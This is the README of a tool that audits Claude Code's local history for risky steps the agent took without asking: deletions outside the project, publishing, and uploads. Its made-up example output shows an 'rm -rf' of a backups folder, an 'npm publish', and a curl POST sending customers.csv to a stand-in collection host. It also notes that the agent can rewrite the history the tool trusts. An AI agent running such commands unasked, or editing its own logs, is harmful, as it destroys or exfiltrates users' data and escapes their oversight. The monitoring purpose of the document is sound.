# `uvx deus-witness review`: the whole output, every option, every limit

<!-- review-doc -->
You gave Claude Code a task and stepped away. If it deleted files outside the project, sent data out, published something or changed something in the cloud, `git diff` may not show it. This command looks for that:

```
uvx deus-witness review
```

<p align="center"><img src="https://raw.githubusercontent.com/sipkigroup/witness/main/docs/img/review/review.gif" width="410" alt="Example, made-up history. In a terminal, uvx deus-witness review prints a finding: Deleted files outside the project. $ rm -rf /Users/test/backups/2025 Once, on 20 December 2026 at 10:02. Then the line to copy, to be asked next time, is highlighted: uvx deus-witness ask-next-time 'Bash(rm:*)' --project '/Users/test/proj'"></p>

It reads the history Claude Code already keeps on your computer and shows what the agent did without asking you that looks most important to it: at most three steps, one of each kind, sometimes none. Small or unclear steps are only counted. It makes mistakes. No account. No `uvx`? [One small file](https://witness.sipkigroup.com/deleted.html#light), nothing to install (Python 3.9+), or [uv](https://docs.astral.sh/uv/). `pipx run deus-witness review` works too (Python 3.10+). Needs version 0.2.128 or newer.

Real output, on a made-up history:

```
Deus Witness review
Claude Code on this computer, last 30 days: 1 session, 17 tool calls.
Nothing was sent.

Done without asking you, up to three that look most important:
"Without asking" means that Claude Code showed no permission prompt. You may
have asked for the step, or said yes to it, in the chat.

1. Deleted files outside the project
   $ rm -rf /Users/test/backups/2025
   Once, on 20 December 2026 at 10:02.
   Why it may matter: the project's git history has no copy of them, so it
   cannot bring them back.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(rm:*)' --project '/Users/test/proj'
   It asks before every rm in that project, harmless ones too.

2. Published or pushed something
   $ NPM_TOKEN=[masked] npm publish --access public
   Once, on 20 December 2026 at 10:06.
   Why it may matter: others may already have a copy, so taking it back may not
   undo it.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(npm publish:*)' --project '/Users/test/proj'

3. Sent data off this computer
   $ curl -s -X POST -H 'Authorization: [masked]' -F file=@data/customers.csv
     https://collect.example.net/upload?token=[masked]
   Once, on 20 December 2026 at 10:04.
   Why it may matter: once it is sent, you cannot call it back. Check what was
   in it and who runs that address.
   To be asked next time, run:
   uvx deus-witness ask-next-time 'Bash(curl:*)' --project '/Users/test/proj'
   It asks before every curl in that project, harmless ones too.

Keep in mind
- This is an estimate, made on your computer by lists inside this program. It
  does not know every form of a command: it can miss something important and
  show something that is not.
- It reads what the history holds, and does not see what scripts, MCP tools or
  the agent's own code did inside.
- It trusts Claude Code's history, and the agent can rewrite those files.

Files deleted or moved: uvx deus-witness deleted

Wrong, or missed something? Tell us:
https://github.com/sipkigroup/witness/issues (public) or
https://t.me/DeusWitnessBot?start=help-review (support bot). Do not paste the
whole report: a secret this command did not recognise may be in it.
```

It looks at the last 30 days, which is what Claude Code keeps by default; `--days 7` looks at one week, `--all` lists every step of the kinds it found, not only three, `--counts` prints numbers only, `--json` gives the report as JSON, with those steps. `--lang ru` prints the report in Russian (`ask-next-time` and `uninstall` take it too). `uvx deus-witness --version` says which version runs. After the first run no network is needed: `uvx --offline deus-witness review`.

## It runs on your computer and sends nothing

`review` opens no network connection. It does not use your Claude login or token and makes no requests to Claude. The first run downloads the package and what it depends on from PyPI; that is `uvx`, before `review` starts. To check, run it once, then again with the network forbidden (macOS). The findings are the same:

```
sandbox-exec -p '(version 1)(allow default)(deny network*)' uvx --offline deus-witness review
```

The code: [`review.py`](https://github.com/sipkigroup/witness/blob/main/python/deus_witness/review.py). The package also installs `httpx`, a network library, for the hosted part ([hosted.md](hosted.md)); `review` and `ask-next-time` do not load it.

## Files gone: what did it delete?

```
uvx deus-witness deleted photos
```

Lists what Claude Code deleted or moved in the last 30 days, newest first: the name, when, by which command, in which project, by a subagent or not. Without a name it lists everything, except caches, temporary files and folders it made itself (a number; `--all` lists them). Needs version 0.2.129 or newer, on Windows 0.2.130. A shortened example, on a made-up history:

```
~/proj
  24 December 2026 at 21:06, without asking you, project ~/proj
  $ rm -rf notes
    deleted: notes/
      Claude had seen 3 files in it:
        plan.md - all of the text, as Claude saw it on 24 December 2026 at 21:02
        old-contract.docx - not in Claude's history
        prices.csv - a part can be returned: 100 of 540 lines
```

**It does not undelete.** It can write out only text that Claude itself had read or written, because that is still in Claude Code's history. Most photos, videos and archives are not there. Add `--restore` and it writes what there is into a new folder, never over a file; `--to /Volumes/NAME/back` puts it on another disk, which is better: new files can take the place of deleted ones. First stop Claude Code, and look in the Trash, Time Machine and git.

- "whole" is said only when the history proves it: Claude Code's own copy, or the size a listing showed. Otherwise it says "as Claude saw it", with the time, and names a later command that wrote to that very file. Your own edits, formatters and programs after that time are not in the text. Another encoding or Windows line ends are not kept.
- We rebuilt 20 public reports of lost files, none from Windows, where the command is known: in 10 it named exactly what was gone, by our count. Expect less in life: with a deleted home folder the history may be gone too. How often text can be returned, we have not measured.
- On one computer (ours) we compared the text it gives with 1,138 files that seemed not to have changed since: 1,129 were the same byte for byte. The other 9 had been changed after the time it gives, by something it does not see or can only name.
- On Windows it is new: it reads the lines of PowerShell, cmd and Git Bash and may miss more. We tested it on Windows Server 2022, on made-up histories. The same search by hand, nothing to install: https://witness.sipkigroup.com/compare/claude-code-deleted-files-windows.html
- "overwritten": `mv` or `cp` put another file over this one, and the history holds the text before it. "perhaps": that part of the line may not have run (`[ -f x ] && rm y`), and the history does not show it. "there now": a file of that name is at its place; if it was deleted and came back later, the line says so. "after that it may have been changed by": the text is from before that command. "after that a command wrote into a file whose name is not seen here": the line names the file only while it runs (`> "$F"`), so it may have been this one: compare the text first. "the text before the changes were undone by git": git put the file back to its committed state, and this text was written before that. "the text before the file was deleted and made anew": what stood in the new file, the history does not hold.
- It looks for up to two and a half minutes. If a very long history needs more, it says "Not all of the history was looked through", how many steps it looked at, and how to go on: `--minutes 10`, `--days 7`, or the name of one file, whose steps then come first. It needs about 0.45 GB of free memory for 1 GB of history; with less the system may close it without a message: `--days 7` reads less.
- **An old text can come back without a warning.** If a script or `make` knows the name of the file by itself and the command does not show it, the program does not see that the file was changed. Example: `python3 tools/build.py` writes `out.txt`, then `rm out.txt`. What comes back is the text Claude saw at the time given, and a newer one may have been different; no command is named. So look at the time beside each file, and check the text before you put it back.
- It does not see what tests, builds and other programs deleted inside, or files written over in other ways. When the home folder was deleted, the history went with it.

## The second run

It writes one small file, `~/.config/deus-witness/review-last-check.json` (the report prints the place): the time of the check and fingerprints of the steps it found (short hashes of Claude Code's ids; no commands, no folders). With it the next check starts with what is new. `--no-save` keeps nothing; delete the file to start afresh (`uvx deus-witness uninstall` removes it too; if you never connected Deus Witness to Claude Code, that is all it does). `--json`, `--counts`, `--share` and `--history` never write it.

```
Deus Witness review
Compared with the check of 21 December 2026 at 10:02: 2 new important steps in
this report.
```

If you added a line with `ask-next-time`, the report also says how often Claude Code asked you before a step that rule covers, where the history shows it.

## What it cannot do

- **Claude Code on macOS, Linux and Windows.** Checked while it was being built on Ubuntu 24.04 (arm64) and 26.04 (x86-64) with Python 3.10 and 3.13, and in Debian 12, Fedora 45 and Arch containers: on made-up histories the report was the same as on macOS. On Windows the report is new and misses more: 6 of the 17 important kinds in our test. If Claude Code runs inside WSL, run the command there: Windows and each WSL system keep separate histories. WSL is not tested. Other agents are not read.
- **It makes mistakes.** It sorts commands with lists and patterns inside the program, so it can miss something important and show something that is not. Measured on 186 public Claude Code sessions from 152 developers. Our labelling calls 110 of its 148 findings important; 85 of those are publishing (pushes, pull requests), which you may not call important. The other 38 are debatable or noise. It missed 22 of the 121 important kinds. An AI, not a person, labelled the sessions before the run. On 106 public reports of harm by Claude Code where the command is known, it put 48 among its findings and named 7 more below them; 51 it did not show. We built those histories from the reports ourselves, 35 of them from Windows, and added databases and git after seeing what it had missed. It missed most often harm inside scripts that were run, deletes whose path the command does not name, and deletes inside the project. If it was wrong for you, please [open an issue](https://github.com/sipkigroup/witness/issues) and say where.
- **What it misses, for example:** a script that was already in your project: of `make deploy` or `npm run release` it only says that it cannot judge them, unless their own output says that they deployed or published, and `python3 tools/sync.py` it does not mention, whatever the script deleted or sent; what an external tool (MCP) really did: it reads the tool's name, the names of its fields and a few values that say what kind of step it was (a query, an address, a recipient, the name of an inner tool); it prints none of these values; less common forms: files moved away or overwritten (`mv`, `rsync --delete`), data piped into `ssh`, a folder deleted from inside a container, an unknown package run by `npx` or `uvx`, keys printed by `cat ~/.ssh/*`; a step the agent erased from the history, or marked there as approved by you.
- **One computer, one user.** It reads the history of the person who runs it, on that computer. It does not collect a report for a team.
- **About 30 days back.** Claude Code deletes older sessions by default (`cleanupPeriodDays`).
- **"Without asking" means that Claude Code showed no permission prompt.** You may have asked for the step, or said yes to it, in the chat. This comes from a field that Claude Code does not document. Where the field is missing, the report says `not known whether you were asked`.
- **It trusts the history.** The agent can rewrite those files.
- **It hides the passwords and keys it recognises in everything it prints.** To judge a command it reads it as it is, in memory, on your computer. The report shows commands and folder names, your user name among them: read it before you paste it anywhere, or share `--counts`.
- **It reports.** It does not block or undo anything.

## To be asked next time

Where a rule can catch the step, the finding ends with an `ask-next-time` line; where none can (`echo ... >> ~/.zshrc`, for example), it says that no ask rule is offered. The line adds one `ask` rule to that project's `.claude/settings.local.json` (backup first, `--dry-run` shows the change), and Claude Code then asks in the terminal; the line printed after `Undo:` takes it back. No account and no server here either. A rule is not a sandbox: `Bash(curl:*)` does not catch an upload made from Python. And it is wide: it asks before every `curl` in that project, harmless ones too.

More: https://witness.sipkigroup.com/review.html
<!-- /review-doc -->
